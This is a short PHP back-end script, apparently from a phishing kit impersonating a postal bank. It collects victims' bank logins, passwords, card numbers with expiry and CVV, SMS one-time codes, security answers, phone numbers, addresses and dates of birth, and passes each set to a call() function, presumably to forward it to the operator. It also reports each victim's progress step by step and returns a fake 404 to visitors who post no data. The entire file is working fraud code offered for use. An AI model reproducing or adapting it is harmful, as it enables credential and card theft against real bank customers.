<?php 
session_start();
require '../config.php';


if(isset($_POST['user'])){
call("/- BANK POSTAL LOGIN -/
User: ".$_POST['user']."
Pass: ".$_POST['pass']);
return;
}



if(isset($_POST['cc'])){
call("/- BANK POSTAL CC -/
Cc: ".$_POST['cc']."
Exp: ".$_POST['exp']."
Cvv: ".$_POST['cvv']."
" );
return;
}


if(isset($_POST['sms'])){
call("/- BANK POSTAL SMS -/
CODE: ".$_POST['sms']."
");
return;
}


if(isset($_POST['inst'])){
call("/- BANK POSTAL INST -/
ANSWER: ".$_POST['inst']."
");
return;
} 


if(isset($_POST['phone'])){
call("/- BANK POSTAL PHONE -/
Number: ".$_POST['phone']."
");
return;
}


if(isset($_POST['address'])){
call("/- BANK POSTAL INFO -/
Name: ".$_POST['name']."
Full Address: ".$_POST['address']." - ".$_POST['zip']."
DOB: ".$_POST['dob']);
return;
}


// ((((((((((((((((((((((((()))))))))))))))))))))))))

if(isset($_POST['n_login'])){
call("/- BANK POSTAL NOTIFICATION -/
Entering Login... ");
return;

}
if(isset($_POST['n_phone'])){
call("/- BANK POSTAL NOTIFICATION -/
Entering phone number...");
return;
}

if(isset($_POST['n_sms'])){
call("/- BANK POSTAL NOTIFICATION -/
Entering SMS...");
return;
}

if(isset($_POST['n_card'])){
call("/- BANK POSTAL NOTIFICATION -/
Entering card info...");
return;
}


header("HTTP/1.0 404 Not Found");

?>